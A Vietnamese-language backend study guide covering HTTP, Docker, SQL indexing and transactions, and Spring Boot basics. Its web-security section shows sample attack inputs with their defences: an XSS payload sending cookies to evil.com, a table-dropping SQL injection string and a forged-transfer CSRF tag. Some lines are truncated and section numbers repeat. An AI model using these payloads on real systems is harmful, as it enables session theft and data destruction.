# Backend Fundamentals — Study Guide

> Kiến thức nền tảng cần nắm vững trước khi làm backend / Spring Boot.

## Priority Map — Đánh giá nhanh cái nào cần học

| Topic | Mức quan trọng | Lý do |
|---|---|---|
| CSRF, XSS, SQL Injection | Rất cao | Mọi web app đều phải chống, OWASP Top 10 |
| CORS | Rất cao | FE gọi BE khác domain = gặp ngay |
| Authentication flow (Cookie, JWT, OAuth2) | Rất cao | Mọi app đều có login |
| Rate Limiting | Cao | API nào cũng cần, chống abuse |
| HTTPS / TLS | Cao | Production bắt buộc |
| DDD tactical | Trung bình | Biết concept, áp dụng khi phù hợp |
| DDD strategic | Thấp (cho junior-mid) | Kiến trúc level, senior+ concern |

## Recommended Learning Path

```text
Phase 1 – Nền tảng (không phụ thuộc framework)
|
├── Topic 1: Networking & HTTP
├── Topic 2: OS, Process & Infrastructure
└── Topic 3: Database & Data
|
Phase 2 – Framework (áp dụng nền tảng vào Spring Boot)
└── Topic 4: Spring Boot Internals
```

---

## TOPIC 1: Networking & HTTP

> Mọi thứ backend đều giao tiếp qua network. Hiểu layer này thì debug bất kỳ vấn đề giao tiếp nào đều dễ.

### 1.1 — Network Fundamentals

- OSI Model / TCP-IP stack — 7 layers, data đi từ Application xuống Physical rồi lên lại phía server
- TCP vs UDP — 3-way handshake (`SYN → SYN-ACK → ACK`), reliable delivery, tại sao HTTP chạy trên TCP
- IP Address — IPv4, loopback (`127.0.0.1` vs `0.0.0.0`), private IP ranges (`10.x`, `172.16.x`, `192.168.x`), public IP
- Port — Port range (0–65535), well-known ports (`80, 443, 22, 5432, 6379, 8080`), tại sao port conflict thì app không start được
- DNS — Domain → IP resolution, DNS cache, `/etc/hosts`, A record, CNAME, TTL
- Response structure — Status code (2xx/3xx/4xx/5xx), Headers, Body
- Headers quan trọng — `Content-Type`, `Authorization`, `Accept`, `Cache-Control`, `Set-Cookie`
- Query params vs Path params vs Request body — khi nào dùng cái nào
- Stateless — mỗi request độc lập, server không nhớ request trước

### 1.3 — HTTPS & Security

- Symmetric vs Asymmetric encryption — AES vs RSA/ECDSA, dùng khi nào
- TLS handshake — Certificate exchange, key negotiation, tại sao cần HTTPS
- Certificate — CA, self-signed cert, trust store, key store

### 1.4 — Authentication & Session

- Cookies — `HttpOnly`, `Secure`, `SameSite`, `Domain`, `Path`, expiry
- Server-side session — Session ID trong cookie, server lưu state
- Token-based auth (JWT) — Stateless, structure (`header.payload.signature`), access token vs refresh token
- OAuth2 basics — Authorization Code flow (biết concept)

### 1.5 — REST & API Design

- Resource-based URL — `/users/123/orders` thay vì `/getUserOrders?id=123`
- Idempotency — GET, PUT, DELETE là idempotent; POST thì không
- CORS — Same-origin policy, preflight request (`OPTIONS`), tại sao FE gọi BE bị block, cách config

### 1.6 — Request Lifecycle (trong app server)

- Reverse Proxy & Load Balancer — Nginx/ALB đứng trước app, SSL termination, routing
- Servlet Container (Tomcat) — Spring Boot embed Tomcat, request flow: Client → Tomcat → Filter Chain → DispatcherServlet → Controller → Service → Repository → DB
- Filter Chain — `OncePerRequestFilter`, Security filter, tại sao JWT filter chạy trước Controller

### 1.7 — Web Security Fundamentals (OWASP Top Attacks)

- SQL Injection — Attacker chèn SQL vào input:

```sql
// VULNERABLE:
query = "SELECT * FROM users WHERE name = '" + userInput + "'";
// userInput = "'; DROP TABLE users; --"
// → SELECT * FROM users WHERE name = ''; DROP TABLE users; --'  ← XÓA TABLE

// SAFE: Parameterized query
query = "SELECT * FROM users WHERE name = ?";    // PreparedStatement
stmt.setString(1, userInput);                    // DB treat as DATA, không phải SQL
```

  - JPA/Hibernate tự dùng parameterized queries → safe by default
  - Native query `@Query(nativeQuery = true)` phải dùng `:param`, KHÔNG concat string
  - ORM không phải 100% safe: `@Query("... WHERE name = '" + input + "'")` vẫn vulnerable

- XSS (Cross-Site Scripting) — Attacker inject JavaScript vào page:

```html
// User submit comment: <script>document.location='http://evil.com/steal?cookie='+document.cookie</script>
// Nếu app render comment mà không escape → JS chạy trên browser mọi user xem comment đó
```

  - Stored XSS: Script lưu vào DB, mọi user truy cập page bị ảnh hưởng
  - Reflected XSS: Script trong URL params, chỉ ảnh hưởng user click link
  - Cách chống: Escape/sanitize output HTML, `Content-Security-Policy` header, `HttpOnly` cookie (JS không đọc được cookie)
  - Backend role: validate + sanitize input, set security headers, `HttpOnly` cho session cookie

- CSRF (Cross-Site Request Forgery) — Attacker lừa user gửi request tới site khác:

```html
// User đã login bank.com (có session cookie)
// User vào evil.com, page chứa:
<img src="https://bank.com/transfer?to=attacker&amount=10000" />
// Browser tự gửi request + cookie → bank.com nghĩ user thật → chuyển tiền
```

  - Cách chống:
    - CSRF Token: Server generate random token → embed trong form → submit kèm token → server verify. Attacker không biết token
    - SameSite Cookie: `SameSite=Strict` hoặc `Lax` → browser không gửi cookie cho cross-site requests
    - Stateless API (JWT trong `Authorization` header): không dùng cookie → không bị CSRF. Đây là lý do SPA + JWT thường không cần CSRF prot[unclear]
  - Spring Security: `csrf().disable()` phổ biến cho REST API (không dùng cookie auth). Enable cho server-rendered forms.

- Clickjacking — Attacker nhúng site vào iframe, overlay nút invisible:

```text
// evil.com có iframe chứa bank.com, button "Click to win prize" overlay lên nút "Transfer"
// User click "prize" → thực tế click "Transfer" trên bank.com
```

  - Cách chống: `X-Frame-Options: DENY` hoặc `Content-Security-Policy: frame-ancestors 'none'`

- Rate Limiting — Chống brute force, DDoS, abuse:
  - Login: 5 attempts / phút per IP → block 15 phút
  - API: 100 requests / phút per API key
  - Algorithms: Token Bucket (smooth), Sliding Window (accurate), Fixed Window (simple)
  - Response: `429 Too Many Requests` + `Retry-After: 60` header
  - Implementation: Redis counter (`INCR` + `EXPIRE`), Spring Boot filter, hoặc API Gateway level (Kong, AWS API Gateway)

- Security Headers cheat sheet:

| Header | Giá trị | Chống |
|---|---|---|
| `Content-Security-Policy` | `default-src 'self'` | XSS, data injection |
| `X-Content-Type-Options` | `nosniff` | MIME type sniffing |
| `X-Frame-Options` | `DENY` | Clickjacking |
| `Strict-Transport-Security` | `max-age=31536000; includeSubDomains` | Downgrade HTTPS → HTTP |
| `X-XSS-Protection` | `1; mode=block` | Reflected XSS (legacy) |

- CORS deep dive:
  - Same-origin: protocol + domain + port phải giống nhau. `http://a.com ≠ https://a.com ≠ http://a.com:8080`
  - Preflight: Browser gửi `OPTIONS` trước actual request, server trả `Access-Control-Allow-Origin`
  - `Access-Control-Allow-Credentials: true` → KHÔNG dùng `Access-Control-Allow-Origin: *` (phải specify domain)
  - Spring: `@CrossOrigin(origins = "https://app.example.com")` trên controller, hoặc global `WebMvcConfigurer.addCorsMappings()`

---

## TOPIC 2: OS, Process & Infrastructure

> Hiểu môi trường mà app sống trong đó — từ OS process cho tới Docker container.

### 2.1 — Process & Thread

- Process là gì — PID, isolated memory space, parent-child process
- Thread là gì — Lightweight, shared memory within process, context switching
- Multithreading — Tại sao web server cần nhiều thread, race condition, deadlock (ở mức concept)
- Thread Pool — Tại sao không tạo thread mới cho mỗi request, cách pool reuse thread

### 2.2 — Memory

- Stack vs Heap — Stack cho local variables, Heap cho objects
- Garbage Collection — GC tự dọn heap (Java), tại sao memory leak vẫn xảy ra được (reference giữ lâu)

### 2.3 — Environment Variables & Config

- OS env var — `export KEY=VALUE`, child process inherit từ parent
- Tại sao dùng env var cho secrets — không commit password vào git, 12-factor app principle
- Thứ tự override config — CLI args > env var > profile yml > default yml > placeholder default

### 2.4 — File System & Linux Basics

- Absolute vs Relative path, symlink
- File permissions — `rwx`, `chmod`, `chown`
- Stdin / Stdout / Stderr — 3 streams, pipe (`|`), redirect (`>`, `2>&1`)
- Essential commands — `ps`, `top/htop`, `netstat/ss`, `curl`, `grep`, `tail -f`, `df`, `du`

### 2.5 — Docker

- Image vs Container — Image là blueprint (read-only layers), container là running instance
- Dockerfile — `FROM`, `COPY`, `RUN`, `CMD`, `EXPOSE`, layer caching
- Volume — Persistent data, mount host folder vào container
- Port mapping — `-p 5432:5432` (host:container), tại sao cần expose port

### 2.6 — Docker Networking & Compose

- Bridge network — Container mặc định nằm trong bridge, mỗi container có IP riêng
- Container DNS — Trong compose, dùng service name (`postgres-db`) thay vì IP
- `localhost` trap — `localhost` trong container trỏ về chính container đó, không phải host machine
- Docker Compose — Define multi-container app, `depends_on`, health check, shared network

### 2.7 — Secrets Management (Production)

- Tại sao không hardcode password — Git history giữ mãi, multiple environments cần giá trị khác nhau
- Kubernetes Secrets — Mount secret vào pod dưới dạng env var hoặc file
- Vault / AWS SSM / Azure Key Vault — Centralized secret store, rotation, audit

---

## TOPIC 3: Database & Data

> Hầu hết app đều xoay quanh đọc/ghi data. Hiểu DB sâu thì viết code hiệu quả và ít bug hơn.

### 3.1 — Relational DB Concepts

- Table, Row, Column — Mapping tới Entity/Object trong code
- Primary Key — Natural key vs Surrogate key (UUID, auto-increment)
- Foreign Key — Quan hệ giữa tables, referential integrity
- Schema — Namespace cho tables (ví dụ `garage_data.vehicles`)
- Constraints — NOT NULL, UNIQUE, CHECK, DEFAULT

### 3.2 — SQL Basics (CRUD & Filtering)

- SELECT — `SELECT column1, column2 FROM table`, `SELECT *` (avoid in production, chỉ lấy columns cần)
- INSERT — `INSERT INTO users (name, email) VALUES ('A', 'a@x.com')`, bulk insert: `VALUES (...), (...), (...)`
- UPDATE — `UPDATE users SET name = 'B' WHERE id = 1`, luôn có WHERE (không có = update toàn bộ table)
- DELETE — `DELETE FROM users WHERE id = 1`, luôn có WHERE, soft delete vs hard delete
- WHERE — `=`, `!=`, `>`, `<`, `BETWEEN`, `IN (...)`, `LIKE '%abc%'`, `IS NULL`, `IS NOT NULL`
- AND / OR / NOT — Combine conditions, dùng `()` để group: `WHERE (status = 'A' OR status = 'B') AND age > 18`
- ORDER BY — `ASC` (default), `DESC`, multi-column: `ORDER BY created_at DESC, name ASC`
- LIMIT / OFFSET — `LIMIT 20 OFFSET 40` = page 3 (20 items/page), performance kém ở OFFSET lớn
- DISTINCT — `SELECT DISTINCT status FROM orders`, loại duplicate, tốn performance trên table lớn
- Aliases — `SELECT u.name AS user_name FROM users u`, alias cho table và column

### 3.3 — SQL Joins

- INNER JOIN — Chỉ rows match cả 2 bảng: `SELECT * FROM orders o JOIN users u ON o.user_id = u.id`
- LEFT JOIN — Tất cả rows bảng trái + matched rows bảng phải (NULL nếu không match)
- RIGHT JOIN — Ngược LEFT JOIN, ít dùng (viết lại LEFT JOIN cho dễ đọc)
- FULL OUTER JOIN — Tất cả rows cả 2 bảng, NULL nếu không match
- CROSS JOIN — Mỗi row bảng A kết hợp mỗi row bảng B (cartesian product), hiếm khi dùng
- Self JOIN — Join table với chính nó: `SELECT e.name, m.name AS manager FROM employees e JOIN employees m ON e.manager_id = m.id`
- Multi-table JOIN — `FROM orders o JOIN users u ON ... JOIN products p ON ...`, thứ tự JOIN matters cho readability
- JOIN vs WHERE — `JOIN ON` cho relationship, WHERE cho filtering, kết quả giống nhau nhưng `JOIN ON` rõ ràng hơn

### 3.4 — SQL Aggregation & Grouping

- COUNT — `COUNT(*)` (count rows), `COUNT(column)` (count non-null), `COUNT(DISTINCT column)` (count unique)
- SUM / AVG / MIN / MAX — `SELECT SUM(amount) FROM orders WHERE status = 'COMPLETED'`
- GROUP BY — `SELECT status, COUNT(*) FROM orders GROUP BY status` → count theo từng status
- HAVING — Filter SAU khi group: `SELECT status, COUNT(*) cnt FROM orders GROUP BY status HAVING cnt > 10`
- WHERE vs HAVING — WHERE filter rows trước GROUP BY, HAVING filter groups sau GROUP BY
- Multiple GROUP BY — `SELECT year, month, SUM(revenue) FROM sales GROUP BY year, month`

### 3.5 — Subquery, EXISTS & CASE

- Subquery in WHERE — `SELECT * FROM users WHERE id IN (SELECT user_id FROM orders WHERE amount > 1000)`
- Subquery in FROM — `SELECT * FROM (SELECT user_id, COUNT(*) as cnt FROM orders GROUP BY user_id) sub WHERE sub.cnt > 5`
- Correlated subquery — Subquery reference outer query: `SELECT * FROM users u WHERE EXISTS (SELECT 1 FROM orders o WHERE o.user_id =` [unclear]
- EXISTS vs IN — EXISTS dừng ngay khi tìm thấy 1 row (nhanh hơn cho large subquery result), IN tính toán toàn bộ subquery
- CASE — Conditional logic: `SELECT name, CASE WHEN age < 18 THEN 'minor' WHEN age < 65 THEN 'adult' ELSE 'senior' END AS categor`[unclear]
- COALESCE — `COALESCE(nickname, name, 'Unknown')` → trả về giá trị non-null đầu tiên
- CAST — `CAST(price AS INTEGER)`, convert data type

### 3.6 — Window Functions & CTE

- Window function là gì — Tính toán trên "window" (nhóm rows) mà KHÔNG collapse rows (khác GROUP BY)
- ROW_NUMBER — `ROW_NUMBER() OVER (ORDER BY created_at DESC)` → đánh số thứ tự
- RANK / DENSE_RANK — Xếp hạng, RANK skip numbers khi tie, DENSE_RANK không skip
- PARTITION BY — `ROW_NUMBER() OVER (PARTITION BY user_id ORDER BY created_at DESC)` → đánh số per user
- LAG / LEAD — `LAG(amount, 1) OVER (ORDER BY date)` → lấy giá trị row trước/sau, dùng so sánh period-over-period
- SUM / AVG OVER — `SUM(amount) OVER (PARTITION BY user_id)` → running total per user mà vẫn giữ từng row
- CTE (Common Table Expression) — `WITH active_users AS (SELECT ...) SELECT * FROM active_users WHERE ...`
- Recursive CTE — `WITH RECURSIVE tree AS (...)` → traverse tree structure (org chart, category hierarchy)

### 3.7 — Functions, Procedures & Triggers

- Function (SQL/PL/pgSQL):
  - Input → process → return value, gọi trong SELECT/WHERE
  - `CREATE FUNCTION calc_tax(price NUMERIC) RETURNS NUMERIC AS $$ BEGIN RETURN price * 0.1; END; $$ LANGUAGE plpgsql;`
  - Gọi: `SELECT name, calc_tax(price) FROM products`
  - Dùng khi: Logic tính toán reusable, derived values, validation

- Stored Procedure:
  - Giống function nhưng KHÔNG bắt buộc return value, có thể thay đổi data (INSERT/UPDATE/DELETE)
  - `CREATE PROCEDURE transfer_money(from_id INT, to_id INT, amount NUMERIC) AS $$ BEGIN UPDATE accounts SET balance = balance - amount WHERE id` [unclear]
  - `from_id; UPDATE accounts SET balance = balance + amount WHERE id = to_id; END; $$ LANGUAGE plpgsql;`
  - Gọi: `CALL transfer_money(1, 2, 500.00);`
  - Dùng khi: Business logic phức tạp chạy trên DB, batch operations, tránh nhiều round-trips app ↔ DB

- Trigger Function:
  - Function tự động chạy KHI có event (BEFORE/AFTER INSERT/UPDATE/DELETE) trên table
  - `CREATE FUNCTION update_modified() RETURNS TRIGGER AS $$ BEGIN NEW.updated_at = NOW(); RETURN NEW; END; $$ LANGUAGE plpgsql;`
  - `CREATE TRIGGER set_updated_at BEFORE UPDATE ON users FOR EACH ROW EXECUTE FUNCTION update_modified();`
  - NEW = row mới, OLD = row cũ (trong UPDATE/DELETE)
  - Dùng khi: Audit log, auto-update timestamp, enforce business rules ở DB level, sync denormalized data

- Function vs Procedure vs Trigger:
  - Function: return value, dùng trong query, không có side effect (ideally)
  - Procedure: thực thi logic, có side effect (modify data), gọi bằng CALL
  - Trigger: tự động chạy, react to data changes, transparent cho app code

- Trade-offs — Logic trong DB khó test, khó version control, khó debug. Nên giữ business logic trong app, dùng DB functions/triggers cho data integrity và performance-critical operations

### 3.8 — Transactions & ACID Deep Dive

- Atomicity — All or nothing. Transfer tiền: debit A + credit B phải cùng thành công hoặc cùng rollback
- Consistency — Data luôn hợp lệ SAU transaction (constraints, foreign keys, business rules)
- Isolation — Transaction chạy song song nhìn như chạy tuần tự, tránh dirty/phantom read
- Durability — Commit rồi thì không mất dù server crash (WAL — Write-Ahead Log ghi trước khi apply)
- BEGIN / COMMIT / ROLLBACK — `BEGIN; UPDATE ...; UPDATE ...; COMMIT;` hoặc `ROLLBACK;` nếu lỗi
- Savepoint — `SAVEPOINT sp1; ... ROLLBACK TO sp1;` → partial rollback trong transaction
- Auto-commit — Mỗi statement là 1 transaction nếu không có explicit `BEGIN`, PostgreSQL/JDBC default

### 3.9 — Isolation Levels & Serializability

- Read Uncommitted — Thấy data chưa commit của transaction khác (dirty read), PostgreSQL không support (treat as Read Committed)
- Read Committed (PostgreSQL default) — Chỉ thấy data đã commit, nhưng cùng query chạy 2 lần trong 1 transaction có thể thấy kết quả khác (non-repeatable read)
- Repeatable Read — Snapshot tại thời điểm transaction bắt đầu, query 2 lần cho kết quả giống nhau, nhưng có thể có phantom rows ở một số DB
- Serializable — Strict nhất, transactions chạy song song cho kết quả giống chạy tuần tự. Nếu conflict → 1 transaction bị abort + retry

| Problem | Read Uncommitted | Read Committed | Repeatable Read | Serializable |
|---|---|---|---|---|
| Dirty Read | Có | Không | Không | Không |
| Non-repeatable Read | Có | Có | Không | Không |
| Phantom Read | Có | Có | Có (some DBs) | Không |

- Serializability — Tiêu chuẩn vàng: kết quả concurrent execution = serial execution. Cost: performance giảm, abort rate tăng
- Optimistic vs Pessimistic concurrency — Optimistic: cho chạy, check conflict cuối (Serializable Snapshot Isolation). Pessimistic: lock trước khi đọc/ghi
- PostgreSQL SSI — Serializable dùng Serializable Snapshot Isolation, không lock mà detect conflicts, abort nếu conflict
- Khi nào dùng Serializable — Financial transactions, inventory deduction, seat booking. Phải handle retry khi bị abort

### 3.10 — Commit Protocols (1PC & 2PC)

- 1-Phase Commit (1PC) — Single database:
  - App gửi COMMIT → DB ghi WAL → flush to disk → return OK
  - Đơn giản, nhanh, đúng khi chỉ có 1 resource (1 DB, hoặc 1 DB + 1 message queue cùng hệ thống)
  - Khi nào đủ: monolith app, single database

- 2-Phase Commit (2PC) — Multiple databases / distributed resources:
  - Phase 1 — Prepare: Coordinator hỏi tất cả participants "Bạn có thể commit không?"
    - Participant ghi data + WAL → trả `VOTE_YES` hoặc `VOTE_ABORT`
  - Phase 2 — Commit/Abort: Nếu TẤT CẢ vote YES → Coordinator gửi `COMMIT` cho tất cả. Nếu bất kỳ ai vote ABORT → gửi `ABORT` cho tất cả
  - Blocking problem — Coordinator crash sau Phase 1 → participants bị "stuck" (đã prepare nhưng chưa biết commit hay abort), phải chờ coordinator reco[unclear]
  - Performance — 2 round-trips + 2x log writes, chậm hơn 1PC
  - XA Transactions — Java JTA/XA standard cho 2PC, `XADataSource`, transaction manager coordinate
  - Khi nào dùng: 2 databases cần consistent (hiếm), legacy systems

- Tại sao tránh 2PC khi có thể — Chậm, blocking, single point of failure (coordinator). Thay thế: Saga pattern, eventual consistency, outbox pattern

### 3.5 — Indexing (Deep Dive)

- Không có index — DB scan TOÀN BỘ table (Sequential Scan), 1 triệu rows → scan 1 triệu rows. `O(n)`
- Có index — DB nhảy thẳng tới row cần tìm (Index Scan). `O(log n)`. 1 triệu rows → ~20 bước
- B-tree index (default) — Sorted tree, phù hợp `=`, `<`, `>`, `BETWEEN`, `ORDER BY`, `LIKE 'abc%'` (prefix only)

```sql
CREATE INDEX idx_users_email ON users (email);
-- Giờ: SELECT * FROM users WHERE email = 'a@x.com' → Index Scan (~0.1ms thay vì 500ms)
```

- Composite index — Index trên nhiều columns:

```sql
CREATE INDEX idx_orders_status_date ON orders (status, created_at);
```

  - Leftmost prefix rule — Index (A, B, C) hỗ trợ: `WHERE A`, `WHERE A AND B`, `WHERE A AND B AND C`. KHÔNG hỗ trợ: `WHERE B`, `WHERE C`, `WHERE B` [unclear]
  - Thứ tự columns matters: đặt column hay filter nhất trước (cardinality cao)

- Covering index (INCLUDE) — Index chứa luôn data cần đọc → không cần quay lại table:

```sql
CREATE INDEX idx_users_email_incl ON users (email) INCLUDE (name, avatar);
-- SELECT name, avatar FROM users WHERE email = 'a@x.com' → Index Only Scan (nhanh nhất)
```

- Partial index — Index chỉ 1 phần table (với WHERE condition):

```sql
CREATE INDEX idx_active_users ON users (email) WHERE active = true;
-- Chỉ index active users → index nhỏ hơn, nhanh hơn, ít disk
```

- GIN index — Cho JSONB, full-text search, array columns:

```sql
CREATE INDEX idx_metadata ON products USING GIN (metadata);
-- SELECT * FROM products WHERE metadata @> '{"color": "red"}'
```

- Khi nào KHÔNG nên index:
  - Table < 1000 rows → sequential scan nhanh hơn (fit trong memory)
  - Column ít distinct values (`gender: M/F`) → index không giúp nhiều
  - Write-heavy table → mỗi INSERT/UPDATE phải update index, chậm writes
  - `LIKE '%abc'` (wildcard ở đầu) → B-tree index KHÔNG dùng được

- Index cost — Mỗi index tốn: disk space + write overhead (INSERT/UPDATE chậm hơn) + vacuum overhead. Đừng index mọi column

### 3.6 — EXPLAIN & Query Plan

- `EXPLAIN` — Xem query plan MÀ KHÔNG chạy query:

```sql
EXPLAIN SELECT * FROM users WHERE email = 'a@x.com';
```

- `EXPLAIN ANALYZE` — Chạy query thật + đo actual time:

```sql
EXPLAIN ANALYZE SELECT * FROM orders WHERE user_id = 1 AND status = 'COMPLETED';
```

- Đọc kết quả — các node quan trọng:

| Node | Ý nghĩa | Tốt/Xấu |
|---|---|---|
| Seq Scan | Scan toàn bộ table | Xấu (cho table lớn), thiếu index |
| Index Scan | Dùng index tìm rows, quay lại table lấy data | Tốt |
| Index Only Scan | Chỉ đọc index, không cần table | Rất tốt (covering index) |
| Bitmap Index Scan | Dùng index tạo bitmap, rồi scan table theo bitmap | Ok (cho medium selectivity) |
| Nested Loop | For each row bảng A, scan bảng B | Tốt cho small datasets |
| Hash Join | Hash bảng nhỏ, probe bảng lớn | Tốt cho large unsorted joins |
| Sort | Sort in-memory hoặc on-disk | Xấu nếu on-disk (thiếu memory) |

- Số quan trọng — `actual time=0.01..5.23` (start..end ms), `rows=150` (actual rows), `loops=1`
- Execution time vs Planning time — cuối output, total execution time là metric quan trọng nhất
- Use case: Query chậm 2s → `EXPLAIN ANALYZE` → thấy `Seq Scan on orders (rows=5000000)` → tạo index → `Index Scan (rows=50)` → 2ms

### 3.7 — Query Performance & Optimization

- `SELECT *` — Đừng bao giờ dùng trong production:
  - Lấy 20 columns khi chỉ cần 3 → waste memory + network bandwidth
  - Thêm column mới vào table → query trả thêm data mà code không expect
  - Chặn Index Only Scan (phải quay lại table lấy tất cả columns)
  - `SELECT id, name, email FROM users` thay vì `SELECT * FROM users`

- N+1 Query Problem (ORM/JPA):

```sql
-- 1 query lấy 50 orders
SELECT * FROM orders LIMIT 50;
-- 50 queries lấy user cho mỗi order (N+1)
SELECT * FROM users WHERE id = 1;
SELECT * FROM users WHERE id = 2;
... (50 lần)
```

  - Fix: `JOIN FETCH` (JPA), `@EntityGraph`, `@BatchSize(size=25)`, hoặc viết custom query

- Avoid functions on indexed columns:

```sql
-- BAD: index trên email KHÔNG dùng được (function wrap column)
SELECT * FROM users WHERE LOWER(email) = 'a@x.com';

-- GOOD: tạo expression index
CREATE INDEX idx_users_email_lower ON users (LOWER(email));
-- Hoặc normalize data khi insert (lưu lowercase sẵn)
```

- Pagination hiệu quả:

```sql
-- BAD: OFFSET lớn scan nhiều rows rồi bỏ
SELECT * FROM orders ORDER BY id LIMIT 20 OFFSET 1000000; -- scan 1M rows!

-- GOOD: Keyset/Cursor pagination
SELECT * FROM orders WHERE id > :lastSeenId ORDER BY id LIMIT 20; -- index scan
```

- Bulk operations:

```sql
-- BAD: insert từng row (N round-trips)
INSERT INTO orders VALUES (...); -- lặp 1000 lần

-- GOOD: batch insert (1 round-trip)
INSERT INTO orders VALUES (...), (...), (...), ... ; -- 1000 rows 1 lần

-- BEST (PostgreSQL): COPY command
COPY orders FROM '/path/to/data.csv' CSV;
```

  - JPA: `spring.jpa.properties.hibernate.jdbc.batch_size=25`

- `EXISTS` vs `COUNT` cho check existence:

```sql
-- BAD: count toàn bộ rồi check > 0
SELECT COUNT(*) FROM orders WHERE user_id = 1; -- scan tất cả matching rows

-- GOOD: dừng ngay khi tìm thấy 1
SELECT EXISTS(SELECT 1 FROM orders WHERE user_id = 1); -- tìm 1 row + stop
```

- Tránh OR trên columns khác nhau (index thường không dùng được):

```sql
-- BAD: OR giữa 2 columns → sequential scan
SELECT * FROM users WHERE name = 'John' OR email = 'john@x.com';

-- GOOD: UNION (mỗi query dùng index riêng)
SELECT * FROM users WHERE name = 'John'
UNION
SELECT * FROM users WHERE email = 'john@x.com';
```

- VACUUM & Table Bloat (PostgreSQL) — UPDATE/DELETE không xóa data thật, tạo dead tuples → table phình → scan chậm. `VACUUM` dọn dẹp. Autovacuum chạy tự động nhưng busy tables cần tune
- Connection overhead — Mỗi query = get connection + send query + wait + receive result + return connection. Batch operations giảm round-trips

### 3.8 — Connection & Connection Pooling

- Tại sao mở connection tốn kém — TCP handshake + authentication mỗi lần
- Connection Pool (HikariCP) — Giữ sẵn N connections, reuse thay vì tạo mới
- Config quan trọng — `minimum-idle`, `maximum-pool-size`, `connection-timeout`, `max-lifetime`
- Pool exhaustion — Hết connection thì request phải chờ hoặc timeout

### 3.7 — Schema Migration

- Tại sao không sửa DB bằng tay — Không reproducible, không track được ai đổi gì
- Version-controlled migration — Mỗi change là 1 file SQL có version number
- Flyway / Liquibase — Auto-run migration khi app start, migration history table
- `ddl-auto: none` vs `update` vs `validate` — Tại sao production luôn dùng `none`

### 3.8 — NoSQL & Caching

- Key-Value store (Redis) — In-memory, nhanh, dùng cho cache, session, token blacklist, rate limiting
- Document store (MongoDB) — Schema-flexible, JSON-like, khi nào dùng thay relational
- Caching patterns — Cache-aside (app quản lý), write-through, write-behind
- TTL & Cache invalidation — "2 hard problems in CS: cache invalidation and naming things"

---

## TOPIC 4: Spring Boot Internals

> Framework-specific, nhưng cần hiểu để không code theo kiểu "copy-paste mà không biết tại sao".

### 4.0 — Tại sao Spring tồn tại? (The Problems It Solves)

Spring được tạo ra để giải quyết 4 vấn đề lớn khi viết Java backend. Hiểu 4 vấn đề này thì mọi thứ trong Spring sẽ có lý do.

**VẤN ĐỀ 1: Tight Coupling — "new" ở khắp nơi**

```java
// Không có Spring — bạn tự tạo mọi thứ
class OrderService {
    private UserRepository userRepo = new PostgresUserRepository();   // gắn chặt PostgreSQL
    private EmailService email = new SmtpEmailService();              // gắn chặt SMTP
    private PaymentGateway payment = new StripePaymentGateway();      // gắn chặt Stripe
}
```

Vấn đề:

- Muốn đổi từ PostgreSQL sang MySQL? → Sửa code OrderService
- Muốn test mà không gửi email thật? → Không thể, vì `new SmtpEmailService()` gắn chặt
- 50 classes đều `new PostgresUserRepository()` → đổi 1 chỗ phải sửa 50 files

→ Spring giải quyết bằng: Dependency Injection (DI)

- Bạn KHÔNG tự `new`. Bạn chỉ khai báo "tôi CẦN UserRepository", Spring tìm và đưa cho bạn
- Muốn đổi PostgreSQL → MySQL? Đổi 1 class config, 50 classes kia không sửa gì
- Muốn test? Spring inject MockRepository thay vì real DB

**VẤN ĐỀ 2: Ai tạo và quản lý objects? — Object Lifecycle**

```java
// Không có Spring — bạn tự quản lý mọi thứ
class Application {
    public static void main(String[] args) {
        // Tạo dependencies theo đúng thứ tự (dependency graph)
        DataSource ds = new HikariDataSource(config);    // 1. tạo DB connection pool
        UserRepository userRepo = new UserRepository(ds); // 2. cần ds
        EmailService email = new SmtpEmailService();        // 3. independent
        UserService userService = new UserService(userRepo, email);  // 4. cần 2 + 3
        OrderService orderService = new OrderService(userService);   // 5. cần 4
        // ... 50 services nữa, thứ tự phải đúng, quên 1 cái = NullPointerException
    }
}
```

Vấn đề:

- Thêm 1 service mới → phải sửa main, tính lại thứ tự tạo
- Quên close DataSource khi app shutdown → connection leak
- Muốn tạo 1 instance duy nhất (singleton) → phải tự quản lý

→ Spring giải quyết bằng: IoC Container (Inversion of Control)

- Container tự tạo objects (beans), tự tính thứ tự, tự inject dependencies
- Container quản lý lifecycle: tạo → inject → init → ready → destroy
- Bạn chỉ đánh dấu `@Service`, `@Repository` → Spring lo phần còn lại

**VẤN ĐỀ 3: Boilerplate code — viết đi viết lại cùng 1 thứ**

```java
// Không có Spring — viết JDBC tay
public User findById(Long id) {
    Connection conn = null;
    PreparedStatement stmt = null;
    ResultSet rs = null;
    try {
        conn = dataSource.getConnection();                             // 1. mở connection
        stmt = conn.prepareStatement("SELECT * FROM users WHERE id = ?"); // 2. tạo query
        stmt.setLong(1, id);                                           // 3. set param
        rs = stmt.executeQuery();                                      // 4. execute
        if (rs.next()) {                                               // 5. đọc result
            User user = new User();
            user.setId(rs.getLong("id"));
            user.setName(rs.getString("name"));
            user.setEmail(rs.getString("email"));
            return user;
        }
        return null;
    } catch (SQLException e) {
        throw new RuntimeException(e);                                 // 6. handle exception
    } finally {
        if (rs != null) try { rs.close(); } catch (SQLException e) {}  // 7. close
        if (stmt != null) try { stmt.close(); } catch (SQLException e) {}
        if (conn != null) try { conn.close(); } catch (SQLException e) {}
    }
}
```

30 dòng code cho 1 query đơn giản. Mỗi method query phải lặp lại 30 dòng.

```java
// Có Spring Data JPA — 1 dòng
interface UserRepository extends JpaRepository<User, Long> {
    // findById() đã có sẵn, Spring tự generate implementation
}
```

→ Spring giải quyết bằng: Abstraction + Auto-configuration + Annotations

- `@Entity` → Spring biết class này map tới table
- `JpaRepository` → Spring tự generate CRUD methods
- `@Transactional` → Spring tự quản lý BEGIN/COMMIT/ROLLBACK
- Bạn viết business logic, Spring lo infrastructure

**VẤN ĐỀ 4: Cross-cutting concerns — logic lặp ở mọi nơi**

```java
// Không có Spring — mỗi method phải tự thêm logging, transaction, security check
public Order createOrder(OrderRequest request) {
    log.info("createOrder called");                                    // logging
    if (!securityContext.hasPermission("ORDER_CREATE")) throw ...       // security
    Connection conn = dataSource.getConnection();                       // transaction begin
    try {
        // ... business logic ...
        conn.commit();                                                 // transaction commit
    } catch (Exception e) {
        conn.rollback();                                               // transaction rollback
        throw e;
    } finally {
        log.info("createOrder finished in " + elapsed + "ms");         // logging
        conn.close();
    }
}
// Mỗi method đều copy-paste đống này
```

→ Spring giải quyết bằng: AOP (Aspect-Oriented Programming) + Proxy

